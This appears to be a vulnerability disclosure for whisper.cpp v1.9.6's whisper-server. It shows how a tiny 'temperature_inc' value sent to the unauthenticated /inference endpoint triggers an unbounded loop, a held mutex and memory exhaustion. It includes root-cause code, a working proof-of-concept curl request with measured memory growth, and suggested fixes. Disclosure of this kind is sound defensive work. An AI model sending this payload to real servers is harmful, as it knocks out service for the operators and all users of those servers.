# whisper.cpp 1.9.6 whisper-server tiny `temperature_inc` causes unbounded loop and permanent inference mutex lock (OOM DoS)

**Affected version:** whisper.cpp v1.9.6, commit `c331e9ca30b539cb5104150cabd654b6d6cd011c`
**Affected component:** `examples/server/server.cpp` (lines 589, 833) and `src/whisper.cpp` (lines 7048-7050), `whisper-server`
**Attack vector:** Remote, unauthenticated, single HTTP request
**CWE:** CWE-835 (Loop with Unreachable Exit Condition / Infinite Loop), CWE-400 (Uncontrolled Resource Consumption); exposure factor CWE-306 (Missing Authentication for Critical Function)
**CVSS v3.1:** 7.5 High — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`

## Summary

The `/inference` endpoint parses `temperature_inc` with `std::stof` without a lower bound. A tiny positive float such as `1e-18` passes the `> 0.0f` check and enters the temperature generation loop `for (float t = params.temperature; t < 1.0f + 1e-6f; t += params.temperature_inc) temperatures.push_back(t);`. In single-precision floating point, `t` advances by only `1e-18` per iteration, so the loop is effectively unbounded and continuously appends to `temperatures`. This loop executes inside the `whisper_mutex` critical section held for the entire `/inference` request and does not check `abort_callback`. Even after the client disconnects, the loop continues until the process is OOM-killed, while all subsequent `/inference` and `/load` requests hang indefinitely.

## Root Cause

`examples/server/server.cpp:587-590`:

```cpp
if (req.has_file("temperature_inc"))
{
    params.temperature_inc = std::stof(req.get_file_value("temperature_inc").content);
}
```

`examples/server/server.cpp:833` (`/inference` handler):

```cpp
std::lock_guard<std::mutex> lock(whisper_mutex);
```

`src/whisper.cpp:7048-7055` (`whisper_full_with_state`):

```cpp
std::vector<float> temperatures;
if (params.temperature_inc > 0.0f) {
    for (float t = params.temperature; t < 1.0f + 1e-6f; t += params.temperature_inc) {
        temperatures.push_back(t);
    }
} else {
    temperatures.push_back(params.temperature);
}
```

There is no lower bound on `temperature_inc`, no iteration or capacity limit on `temperatures`, and no `abort_callback` check inside the loop. v1.9.6 has no authentication on `/inference` (see #4197 and #4257).

## Proof of Concept

Build and start v1.9.6 (`c331e9c`) in Release mode:

```sh
cmake -B build -DCMAKE_BUILD_TYPE=Release -DWHISPER_BUILD_SERVER=ON
cmake --build build --target whisper-server -j
./build/bin/whisper-server --host 127.0.0.1 --port 18081 -m models/for-tests-ggml-tiny.bin
```

Baseline inference succeeds:

```sh
curl http://127.0.0.1:18081/inference -F file=@samples/jfk.wav
# {"text":""} (HTTP 200)
```

Single unauthenticated request to trigger the unbounded loop (`--max-time 8` disconnects the client):

```sh
curl --max-time 8 http://127.0.0.1:18081/inference \
     -F file=@samples/jfk.wav \
     -F temperature_inc=0.000000000000000001
# curl: (28) Operation timed out after 8002 milliseconds with 0 bytes received
```

Observed server RSS (from `/proc/<pid>/status`):

| Point | VmRSS |
|---|---|
| Before attack | 85,296 kB |
| Immediately after 8 s client disconnect | 2,881,152 kB |
| ~13 s later | 4,587,740 kB |

After the client has disconnected, the process remains alive and keeps consuming memory, while the lock-holding endpoints are permanently blocked:

```sh
curl --max-time 5 http://127.0.0.1:18081/health
# {"status":"ok"} (HTTP 200 — does not take whisper_mutex)

curl --max-time 5 http://127.0.0.1:18081/load -F "model=models/for-tests-ggml-tiny.bin"
# curl: (28) Operation timed out

curl --max-time 5 http://127.0.0.1:18081/inference -F file=@samples/jfk.wav
# curl: (28) Operation timed out
```

## Impact

A single unauthenticated multipart POST permanently blocks inference and model reload for all clients and drives the process toward OOM termination. Client disconnection does not abort the loop because `abort_callback` is never consulted. The impact is limited to availability; no information disclosure or code execution is claimed.

**CVSS v3.1 scoring rationale:** `AV:N` (network-reachable HTTP endpoint), `AC:L` (no special conditions), `PR:N` (no authentication), `UI:N` (no user interaction), `S:U` (impact confined to the server component), `C:N/I:N` (no confidentiality or integrity impact), `A:H` (persistent denial of service and eventual OOM kill) = **7.5 High**.

## Suggested Fix

1. Enforce a lower bound on `temperature_inc` (for example `>= 0.01f`) and validate `std::stof` input with range checks and exception handling.
2. Cap the size of `temperatures` (for example 64 entries) and break with an error if exceeded.
3. Check `abort_callback` inside the temperature generation loop so client disconnection terminates the request.
4. Add authentication to `/inference` (and other expensive endpoints).

I used AI tooling to help format this report; the vulnerability discovery, reproduction and analysis are my own.
Reported by Xinyu.Su (Information Engineering University, Zhengzhou, China).
